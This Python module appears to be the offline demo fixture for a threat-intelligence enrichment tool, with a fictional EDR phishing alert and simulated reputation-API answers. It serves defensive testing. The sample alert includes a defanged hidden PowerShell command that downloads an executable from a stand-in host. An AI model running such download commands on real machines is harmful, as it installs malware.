"""Offline demo: a sample alert and simulated API answers, so Sift runs with no API keys and no network.

All indicators are fictional: RFC 5737 documentation IPs, the reserved .example TLD, made-up hashes, and the
EICAR antivirus test file. The answers copy the shape of each real API's JSON.
"""
import json

from .sources import vt_id

EICAR = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
PAYLOAD = "4f1c2a9e7b3d5c8f0a6e1d2b9c7f3e5a8d0b4c6e2f1a9d7c3b5e8f0a2d4c6b1e"
UNKNOWN = "9b8a7c6d5e4f30211f2e3d4c5b6a79881a2b3c4d5e6f708192a3b4c5d6e7f809"

ALERT = f"""\
[EDR] HIGH - Suspicious PowerShell download and outbound C2 connection
Host: FIN-WS-0142 (10.20.30.15)   User: CORP\\s.haddad   Time: 2026-12-21 09:14:52 +04:00

User opened a link from an email sent by billing[@]invoice-portal[.]example:
    hxxps://invoice-portal[.]example/office365/login.php
Two minutes later powershell.exe ran:
    powershell -w hidden -c "iwr hxxp://cdn-update[.]example/patch/kb5021.exe -OutFile $env:TEMP\\kb5021.exe"
Dropped file kb5021.exe  SHA256 {PAYLOAD}
Also on disk: test.txt  SHA256 {EICAR}
              notes.dat SHA256 {UNKNOWN}
kb5021.exe connected to 203.0.113.45:443 every 60s (beacon).
Firewall also logged inbound SSH attempts from 198.51.100.23 and a DNS query to resolver 192.0.2.10.
"""

_abuse = lambda score, reports, isp, usage, cc, tor=False: {"data": {  # noqa: E731
    "abuseConfidenceScore": score, "totalReports": reports, "isp": isp, "usageType": usage, "countryCode": cc,
    "isTor": tor, "isWhitelisted": False, "lastReportedAt": "2026-12-21T07:02:11+00:00"}}
_vt = lambda mal, sus, harmless, undetected, **extra: {"data": {"attributes": {  # noqa: E731
    "last_analysis_stats": {"malicious": mal, "suspicious": sus, "harmless": harmless, "undetected": undetected},
    **extra}}}

# (API host, indicator) -> simulated answer. Anything not listed gets the API's own "not found" answer.
RESPONSES = {
    ("api.abuseipdb.com", "203.0.113.45"): _abuse(100, 1284, "Example Hosting Ltd", "Data Center/Web Hosting/Transit", "NL"),
    ("api.abuseipdb.com", "198.51.100.23"): _abuse(41, 37, "Example Broadband", "Fixed Line ISP", "BR"),
    ("api.abuseipdb.com", "192.0.2.10"): _abuse(0, 0, "Example Public DNS", "Data Center/Web Hosting/Transit", "US"),
    ("www.virustotal.com", "203.0.113.45"): _vt(14, 2, 61, 17, as_owner="Example Hosting Ltd"),
    ("www.virustotal.com", "198.51.100.23"): _vt(1, 1, 66, 26, as_owner="Example Broadband"),
    ("www.virustotal.com", "192.0.2.10"): _vt(0, 0, 70, 24, as_owner="Example Public DNS"),
    ("www.virustotal.com", "invoice-portal.example"): _vt(6, 1, 58, 28, registrar="Example Registrar LLC"),
    ("www.virustotal.com", "https://invoice-portal.example/office365/login.php"): _vt(9, 2, 60, 26, tags=["phishing"]),
    ("www.virustotal.com", "http://cdn-update.example/patch/kb5021.exe"): _vt(11, 0, 55, 30),
    ("www.virustotal.com", "cdn-update.example"): _vt(4, 1, 62, 26, registrar="Example Registrar LLC"),
    ("www.virustotal.com", PAYLOAD): _vt(48, 0, 0, 24, meaningful_name="kb5021.exe", type_description="Win32 EXE",
                                         popular_threat_classification={"suggested_threat_label": "trojan.agenttesla/msil"}),
    ("www.virustotal.com", EICAR): _vt(62, 0, 0, 10, meaningful_name="eicar.com", type_description="Text",
                                       popular_threat_classification={"suggested_threat_label": "virus.eicar/test"}),
    ("urlhaus-api.abuse.ch", "203.0.113.45"): {"query_status": "ok", "url_count": "3",
        "urlhaus_reference": "https://urlhaus.abuse.ch/host/203.0.113.45/",
        "urls": [{"url_status": "online"}, {"url_status": "offline"}, {"url_status": "offline"}]},
    ("urlhaus-api.abuse.ch", "cdn-update.example"): {"query_status": "ok", "url_count": "1",
        "urlhaus_reference": "https://urlhaus.abuse.ch/host/cdn-update.example/", "urls": [{"url_status": "online"}]},
    ("urlhaus-api.abuse.ch", "http://cdn-update.example/patch/kb5021.exe"): {"query_status": "ok",
        "threat": "malware_download", "url_status": "online", "tags": ["AgentTesla", "exe"],
        "urlhaus_reference": "https://urlhaus.abuse.ch/url/0000001/"},
    ("urlhaus-api.abuse.ch", PAYLOAD): {"query_status": "ok", "signature": "AgentTesla", "file_type": "exe",
        "urlhaus_download": "https://urlhaus-api.abuse.ch/v1/download/" + PAYLOAD + "/"},
    ("threatfox-api.abuse.ch", "203.0.113.45"): {"query_status": "ok", "data": [{"id": "1000001",
        "ioc": "203.0.113.45:443", "threat_type": "botnet_cc", "threat_type_desc": "Botnet C2 server",
        "malware_printable": "AgentTesla", "confidence_level": 100, "first_seen": "2026-12-19 22:41:07 UTC",
        "tags": ["AgentTesla", "c2"]}]},
    ("mb-api.abuse.ch", PAYLOAD): {"query_status": "ok", "data": [{"sha256_hash": PAYLOAD, "signature": "AgentTesla",
        "file_type": "exe", "file_name": "kb5021.exe", "first_seen": "2026-12-20 06:12:44", "tags": ["AgentTesla"]}]},
}

NOT_FOUND = {"urlhaus-api.abuse.ch": {"query_status": "no_results"},
             "threatfox-api.abuse.ch": {"query_status": "no_result"},
             "mb-api.abuse.ch": {"query_status": "hash_not_found"},
             "www.virustotal.com": {"_not_found": True}}

KEYS = {"ABUSEIPDB_API_KEY": "demo", "VT_API_KEY": "demo", "ABUSECH_AUTH_KEY": "demo"}


class DemoHttp:
    """Stands in for sources.Http: answers from RESPONSES instead of the network."""

    def __init__(self):
        self.calls = []

    def request(self, method, url, headers=None, data=None, min_interval=0.0):
        self.calls.append(url)
        sent = url + " " + json.dumps(data)
        for (host, value), answer in RESPONSES.items():
            ident = vt_id({"type": "url", "value": value}) if value.startswith("http") else value
            if host in url and (f'"{value}"' in sent or url.endswith("/" + ident) or f"={value}&" in url):
                return answer
        for host, answer in NOT_FOUND.items():
            if host in url:
                return answer
        raise AssertionError(f"demo has no answer for {url}")  # AbuseIPDB always has data on a public IP

    def save(self):
        pass
